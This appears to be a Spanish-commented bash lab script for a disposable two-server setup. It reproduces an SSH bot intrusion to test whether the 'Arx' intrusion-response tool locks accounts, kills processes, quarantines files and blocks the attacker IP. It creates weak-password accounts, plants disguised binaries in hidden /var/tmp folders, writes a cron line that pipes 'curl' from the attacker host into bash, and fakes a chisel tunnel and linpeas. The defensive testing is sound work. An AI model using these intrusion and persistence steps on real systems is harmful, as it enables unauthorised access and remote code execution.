#!/usr/bin/env bash
# Una intrusión real (B83), reproducida contra un servidor con Arx en --enforce, sin
# nadie que conteste: el bot entró por SSH con contraseña en «test», dejó su programa en /var/tmp/.update-logs y un
# crontab que baja y ejecuta código cada 30 min. Arx 0.0.9.2 lo vio todo por separado y esperó a una persona.
# Aquí Arx tiene que contenerlo solo, en menos de PLAZO segundos: la cuenta bloqueada, sus procesos terminados (con su
# programa como evidencia), el crontab a la cuarentena, la IP de origen bloqueada y un incidente crítico que diga cómo
# deshacerlo. Después, dos herramientas de intruso desde otra cuenta normal: un túnel con los argumentos de chisel
# (binario renombrado) y un kit de escalada (linpeas).
#
# Dos servidores de pruebas (p. ej. dos VPS en la nube): la VÍCTIMA, limpia, y un ATACANTE con otra IP pública que pueda
# entrar por SSH a la víctima (si el atacante fuera tu máquina, Arx bloquearía tu IP: por eso otro servidor).
#   ARX_VICTIM="-F cfg victima" ARX_ATTACKER="-F cfg atacante" ARX_PACKAGE=dist/arx_0.1.0~rc5_all.deb \
#     bash lab/intrusion-lab.sh  < palabra
# La palabra de autorización de Arx llega por la entrada estándar (no queda en el historial). Sin ARX_PACKAGE, el
# paquete se construye en la víctima desde este árbol. Ejecuta un ataque DE VERDAD (cuentas con contraseña débil):
# solo en servidores de laboratorio, que se destruyen después.
set -uo pipefail
cd "$(dirname "$0")/.."
: "${ARX_VICTIM:?ARX_VICTIM=\"opciones ssh destino\" (la víctima, como root)}"
: "${ARX_ATTACKER:?ARX_ATTACKER=\"opciones ssh destino\" (el atacante, como root)}"
PLAZO=${ARX_INTRUSION_DEADLINE:-120}
# ARX_INTRUSION_PREEXISTING=1: la infección ya estaba al actualizar: la intrusión ocurre con Arx PARADO y Arx arranca
# después; tiene que erradicar lo que ya estaba
PREEXISTING=${ARX_INTRUSION_PREEXISTING:-0}
# ARX_INTRUSION_LEARNING=1: el minuto cero (rc7, punto 4 de Mauricio): Arx recién instalado con «¿Empezar a proteger ya?»,
# SIN sellar y SIN --enforce, aprendiendo. El ataque llega mientras aprende: se contiene igual, y nada suyo se aprende
LEARNING=${ARX_INTRUSION_LEARNING:-0}
WORD=$(head -1)
[ -n "$WORD" ] || { echo "falta la palabra de autorización por la entrada estándar"; exit 2; }
v() { ssh $ARX_VICTIM "bash -c $(printf %q "$1")"; }
a() { ssh $ARX_ATTACKER "bash -c $(printf %q "$1")"; }
PASS=0; FAIL=0
ok() { echo "  ✓ $1"; PASS=$((PASS + 1)); }
ko() { echo "  ✗ $1"; FAIL=$((FAIL + 1)); }
check() { if v "$2" >/dev/null 2>&1; then ok "$1"; else ko "$1"; fi; }

VICTIM_IP=$(v "curl -s4 --max-time 10 https://api.ipify.org || hostname -I | cut -d' ' -f1")
ATTACKER_IP=$(a "curl -s4 --max-time 10 https://api.ipify.org || hostname -I | cut -d' ' -f1")
echo "▸ víctima $VICTIM_IP · atacante $ATTACKER_IP"
[ -n "$VICTIM_IP" ] && [ -n "$ATTACKER_IP" ] && [ "$VICTIM_IP" != "$ATTACKER_IP" ] || { echo "IPs no válidas"; exit 2; }

echo "▸ 1. la víctima: dos cuentas normales con contraseña débil y SSH con contraseña (como en la intrusión real), ANTES de sellar"
v "id test >/dev/null 2>&1 || useradd -m -s /bin/bash test; echo test:test123 | chpasswd
   id bob >/dev/null 2>&1 || useradd -m -s /bin/bash bob; echo bob:bob12345 | chpasswd
   id carol >/dev/null 2>&1 || useradd -m -s /bin/bash carol; echo carol:carol123 | chpasswd
   printf 'PasswordAuthentication yes\nKbdInteractiveAuthentication no\n' > /etc/ssh/sshd_config.d/00-lab.conf
   systemctl reload ssh 2>/dev/null || systemctl reload sshd
   apt-get -o DPkg::Lock::Timeout=300 update -qq >/dev/null 2>&1   # una imagen recién creada no ve auditd sin esto
   DEBIAN_FRONTEND=noninteractive apt-get -o DPkg::Lock::Timeout=300 install -y -qq cron python3 sshpass >/dev/null 2>&1 || true
   systemctl enable --now cron >/dev/null 2>&1 || true"

echo "▸ 2. Arx: el paquete, setup sin terminal, aprender, sellar y el servicio en --enforce"
v "rm -rf /root/arxsrc && mkdir -p /root/arxsrc"
if [ -n "${ARX_PACKAGE:-}" ]; then
    ssh $ARX_VICTIM "cat > /root/arxsrc/$(basename "$ARX_PACKAGE")" < "$ARX_PACKAGE"
    PKG=/root/arxsrc/$(basename "$ARX_PACKAGE")
else
    git ls-files -z | COPYFILE_DISABLE=1 tar --null -T - -czf - | ssh $ARX_VICTIM "tar -xzf - -C /root/arxsrc 2>/dev/null"
    v "cd /root/arxsrc && DEBIAN_FRONTEND=noninteractive apt-get install -y -qq dpkg-dev >/dev/null 2>&1; \
       bash packaging/build-deb.sh >/dev/null" || { echo "no se pudo construir el paquete"; exit 1; }
    PKG=$(v "ls /root/arxsrc/dist/arx_*_all.deb | tail -1")
fi
# el guion va como fichero; la palabra, sola por la entrada estándar (no queda en ningún fichero ni en argv)
ssh $ARX_VICTIM "cat > /root/arx-prep.sh" <<'PREP'
set -euo pipefail
PKG=$1; LEARNING=$2; WORD=$(head -1)
DEBIAN_FRONTEND=noninteractive apt-get -o DPkg::Lock::Timeout=300 install -y -qq "$PKG" >/dev/null
umask 077
if [ "$LEARNING" = 1 ]; then   # minuto cero: el asistente termina con el triaje y el servicio, sin sellar ni --enforce
    printf '{"lang": "en", "admin_name": "labadmin", "require_key": false, "start_now": true}\n' > /root/arx-answers.json
    printf '%s\n' "$WORD" | arx setup --answers /root/arx-answers.json --word-stdin > /root/arx-setup.log 2>&1
    rm -f /root/arx-answers.json
    sleep 20
else
    printf '{"lang": "en", "admin_name": "labadmin", "require_key": false}\n' > /root/arx-answers.json
    printf '%s\n' "$WORD" | arx setup --answers /root/arx-answers.json --word-stdin >/dev/null
    rm -f /root/arx-answers.json
    arx recon >/dev/null; arx learn >/dev/null; sleep 3; arx learn >/dev/null; arx learn --seal >/dev/null
    arx service install --enforce >/dev/null
    systemctl start arx; sleep 20
fi
echo "  $(arx --version) · $(systemctl is-active arx)"
PREP
printf '%s\n' "$WORD" | ssh $ARX_VICTIM "bash /root/arx-prep.sh $PKG $LEARNING; rc=\$?; rm -f /root/arx-prep.sh; exit \$rc" \
    || { echo "no se pudo preparar Arx"; exit 1; }
v "systemctl is-active arx" | grep -qx active || { echo "arx no está activo"; exit 1; }
SINCE=$(v "date -u +%Y-%m-%dT%H:%M:%S")
if [ "$LEARNING" = 1 ]; then
    check "el asistente hizo el triaje antes de proteger" "grep -q 'Arx triage' /root/arx-setup.log"
    check "la línea base NO está sellada (aprende mientras vigila)" \
          "python3 -c \"import json,sys; sys.exit(1 if json.load(open('/var/lib/arx/baseline.json'))['meta'].get('sealed') else 0)\""
    # testigo: la unidad está y se lee
    check "el servicio corre sin --enforce" "test -r /etc/systemd/system/arx.service && ! grep -q -- '--enforce' /etc/systemd/system/arx.service"
fi

echo "▸ 3. el ataque desde $ATTACKER_IP: contraseña, programa oculto en /var/tmp y crontab que baja y ejecuta"
a "command -v sshpass >/dev/null || { apt-get update -qq >/dev/null 2>&1; \
   DEBIAN_FRONTEND=noninteractive apt-get install -y -qq sshpass >/dev/null 2>&1; }"
if [ "$PREEXISTING" = 1 ]; then
    v "systemctl stop arx"   # la infección ya estaba cuando llega la versión nueva
    echo "  (Arx parado: la infección ocurre sin él)"
fi
T0=$(date +%s)
# el C2 es el propio atacante, en su puerto 22 (el único que su cortafuegos de laboratorio deja): lo que se mide es que
# la conexión salga, quede registrada por cuenta y se corte. gogu, como en la intrusión real, se deja sin ejecutar
a "sshpass -p test123 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no \
     test@$VICTIM_IP 'mkdir -p /var/tmp/.update-logs && cp /bin/sleep /var/tmp/.update-logs/Update && cp /bin/sleep /tmp/cache
       cp /bin/sleep /dev/shm/gogu
       printf \"#!/bin/bash\ncurl -s --max-time 5 http://$ATTACKER_IP:22/.x/black3 | bash\n\" > /var/tmp/.update-logs/.c
       chmod +x /var/tmp/.update-logs/.c
       (setsid /var/tmp/.update-logs/Update 86400 </dev/null >/dev/null 2>&1 &)
       (setsid /tmp/cache 86401 </dev/null >/dev/null 2>&1 &)
       (crontab -l 2>/dev/null; echo \"* * * * * /var/tmp/.update-logs/.c\";
        echo \"@reboot /var/tmp/.update-logs/Update 86400\") | crontab -
       /var/tmp/.update-logs/.c >/dev/null 2>&1
       sleep 1; pgrep -u test -f Update >/dev/null && echo dentro'" || echo "  (el atacante no pudo entrar)"
if [ "$PREEXISTING" = 1 ]; then
    sleep 70   # el cron del bot llama a su C2 al menos una vez más, sin Arx
    T0=$(date +%s)
    v "systemctl start arx"
    echo "  (Arx arranca ahora: tiene que erradicar lo que ya estaba)"
fi
T_STEP2=$(date +%s.%N)   # P0-2: el segundo paso (su programa ya corre) está hecho: desde aquí, < 5 s

echo "▸ 4. sin nadie que conteste: ¿lo contiene Arx solo en menos de ${PLAZO} s?"
CONTAINED=""
while [ $(( $(date +%s) - T0 )) -lt "$PLAZO" ]; do
    if v "passwd -S test | awk '{print \$2}' | grep -qx L && ! pgrep -u test -f /var/tmp/.update-logs/Update >/dev/null"; then
        CONTAINED=$(( $(date +%s) - T0 )); T_DONE=$(date +%s.%N); break
    fi
    sleep 1
done
if [ -n "$CONTAINED" ]; then ok "contenido solo en ${CONTAINED} s (plazo ${PLAZO} s)"; else ko "no se contuvo en ${PLAZO} s"; fi
# la hora exacta la dice el incidente de Arx (su reloj), no este sondeo de 1 s por SSH
STEP2_S=$(v "python3 - <<'PY'
import json, datetime
at = None
for line in open('/var/lib/arx/incidents.jsonl'):
    e = json.loads(line)
    if e.get('finding_kind') == 'intrusion' and 'test' in str(e.get('detail')):
        at = e.get('at'); break
print(at or '')
PY")
if [ -n "$STEP2_S" ] && [ "$PREEXISTING" != 1 ]; then   # con la infección previa, el segundo paso fue sin Arx
    SECS=$(python3 -c "import datetime,sys; a=datetime.datetime.fromisoformat('$STEP2_S').timestamp(); print(round(a-$T_STEP2, 1))")
    if python3 -c "import sys; sys.exit(0 if $SECS < 5 else 1)"; then ok "desde el segundo paso: ${SECS} s (P0-2: < 5 s)"
    else ko "desde el segundo paso: ${SECS} s (P0-2 pide < 5 s)"; fi
fi
sleep 5
check "la cuenta test, bloqueada (contraseña)" "passwd -S test | awk '{print \$2}' | grep -qx L"
# testigo: la cuenta test existe (pgrep de una cuenta que no hay sale con 2, y «!» lo daría por bueno)
check "ningún proceso de test sigue vivo" "id test >/dev/null && ! pgrep -u test >/dev/null"
# testigo: crontab está y la cuenta existe
check "el crontab que llamaba a su C2 ya no está" "command -v crontab >/dev/null && id test >/dev/null && ! crontab -u test -l 2>/dev/null | grep -q update-logs"
check "el programa del bot, guardado como evidencia" "ls /var/lib/arx/vault/quarantine/ 2>/dev/null | grep -q Update || \
       ls -R /var/lib/arx/ 2>/dev/null | grep -q 'Update'"
check "la IP de origen ($ATTACKER_IP), bloqueada en el cortafuegos" "nft list ruleset | grep -q '$ATTACKER_IP'"
check "su C2 ($ATTACKER_IP:22), cortado en salida" "nft list set inet arx c2_out4 | grep -q '$ATTACKER_IP . 22'"
# testigo: Arx lo apuntó en su registro de incidentes (no basta con que no esté)
check "lo que dejó sin ejecutar (/dev/shm/gogu), a la cuarentena" "grep -qF /dev/shm/gogu /var/lib/arx/incidents.jsonl && [ ! -e /dev/shm/gogu ]"
# testigo: Arx lo apuntó en su registro de incidentes
check "su script del C2 (.c), a la cuarentena" "grep -qF /var/tmp/.update-logs/.c /var/lib/arx/incidents.jsonl && [ ! -e /var/tmp/.update-logs/.c ]"
check "un incidente crítico de intrusión con cómo deshacerlo" \
      "grep -F '\"finding_kind\": \"intrusion\"' /var/lib/arx/incidents.jsonl | grep -q 'arx unlock test'"
if a "timeout 20 sshpass -p test123 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
        -o PubkeyAuthentication=no -o ConnectTimeout=10 test@$VICTIM_IP true" >/dev/null 2>&1; then
    ko "el atacante aún puede volver a entrar"
else
    ok "el atacante ya no puede volver a entrar"
fi
check "Arx sigue activo" "systemctl is-active arx | grep -qx active"
if [ "$LEARNING" = 1 ]; then
    v "arx learn >/dev/null 2>&1"   # una muestra más, ahora: lo del ataque no puede entrar en lo normal
    # testigo: la base se leyó (python sale bien y da su conjunto)
    check "nada del bot se aprendió como normal (su programa)" \
          "o=\$(python3 -c \"import json; b=json.load(open('/var/lib/arx/baseline.json')); print(b['sets'].get('executables', {}))\") && ! grep -q update-logs <<<\"\$o\""
    # testigo: la base se leyó (python sale bien y da su conjunto)
    check "nada del bot se aprendió como normal (su acceso)" \
          "o=\$(python3 -c \"import json; b=json.load(open('/var/lib/arx/baseline.json')); print(b['sets'].get('login_users', {}))\") && ! grep -q 'test@' <<<\"\$o\""
fi

echo "▸ 5. herramientas de intruso desde otra cuenta normal (bob): un túnel renombrado y un kit de escalada"
# el atacante ya está bloqueado: bob entra por SSH con su contraseña desde la propia víctima (127.0.0.1, que Arx nunca
# bloquea), como un segundo intruso que ya la tenía. Con «su - bob» no valdría: la sesión seguiría siendo de root
# (loginuid) y lo de quien administra solo se avisa.
v "sshpass -p bob12345 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no \
     bob@127.0.0.1 'printf \"#!/bin/sh\nsleep 3600\n\" > /tmp/linpeas.sh; chmod +x /tmp/linpeas.sh
       (setsid python3 -c \"import time; time.sleep(3600)\" client 203.0.113.9:8000 R:socks </dev/null >/dev/null 2>&1 &)
       (setsid sh /tmp/linpeas.sh </dev/null >/dev/null 2>&1 &)
       sleep 1'" || echo "  (bob no pudo entrar)"
T1=$(date +%s); BOB=""
while [ $(( $(date +%s) - T1 )) -lt "$PLAZO" ]; do
    if v "passwd -S bob | awk '{print \$2}' | grep -qx L"; then BOB=$(( $(date +%s) - T1 )); break; fi
    sleep 3
done
check "el túnel con argumentos de chisel, visto como herramienta de intruso" \
      "grep -F '\"finding_kind\": \"attack_tool\"' /var/lib/arx/incidents.jsonl | grep -q tunnel"
check "el kit de escalada, visto" \
      "grep -F '\"finding_kind\": \"attack_tool\"' /var/lib/arx/incidents.jsonl | grep -q linpeas"
if [ -n "$BOB" ]; then ok "bob, contenido solo en ${BOB} s"; else ko "bob no se contuvo en ${PLAZO} s"; fi
# testigo: la cuenta bob existe
check "ningún proceso de bob sigue vivo" "id bob >/dev/null && ! pgrep -u bob >/dev/null"

echo "▸ 6. un bot más discreto (carol): sin descargar nada desde cron, solo su binario oculto y un @reboot"
# sin la línea crítica del crontab, la intrusión la confirman el acceso nuevo y un programa oculto en /var/tmp lanzado
# desde esa sesión desconocida (aunque los dos aparezcan en el mismo barrido)
v "sshpass -p carol123 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no \
     carol@127.0.0.1 'mkdir -p /var/tmp/.font-cache && cp /bin/sleep /var/tmp/.font-cache/kthreadd
       (setsid /var/tmp/.font-cache/kthreadd 86402 </dev/null >/dev/null 2>&1 &)
       (crontab -l 2>/dev/null; echo \"@reboot /var/tmp/.font-cache/kthreadd 86402\") | crontab -
       sleep 1'" || echo "  (carol no pudo entrar)"
T2=$(date +%s); CAROL=""
while [ $(( $(date +%s) - T2 )) -lt "$PLAZO" ]; do
    if v "passwd -S carol | awk '{print \$2}' | grep -qx L"; then CAROL=$(( $(date +%s) - T2 )); break; fi
    sleep 3
done
if [ -n "$CAROL" ]; then ok "carol, contenida sola en ${CAROL} s"; else ko "carol no se contuvo en ${PLAZO} s"; fi
# testigo: la cuenta carol existe
check "ningún proceso de carol sigue vivo" "id carol >/dev/null && ! pgrep -u carol >/dev/null"
# testigo: crontab está y la cuenta existe
check "su @reboot ya no está" "command -v crontab >/dev/null && id carol >/dev/null && ! crontab -u carol -l 2>/dev/null | grep -q kthreadd"

echo "▸ 7. lo que quedó escrito"
v "grep -h '\"finding_kind\": \"intrusion\"' /var/lib/arx/incidents.jsonl | python3 -c '
import json, sys
for line in sys.stdin:
    e = json.loads(line)
    print(\"   \", e.get(\"at\", \"\")[:19], e.get(\"detail\"))
    for x in str(e.get(\"status\") or \"\").splitlines()[1:]:
        print(\"   \", x)'"
v "journalctl -u arx --since '$SINCE' --no-pager -o cat | grep -E 'Traceback|Error|failed' | head -5" || true
echo "▸ resultado: $PASS bien, $FAIL mal"
[ "$FAIL" -eq 0 ]
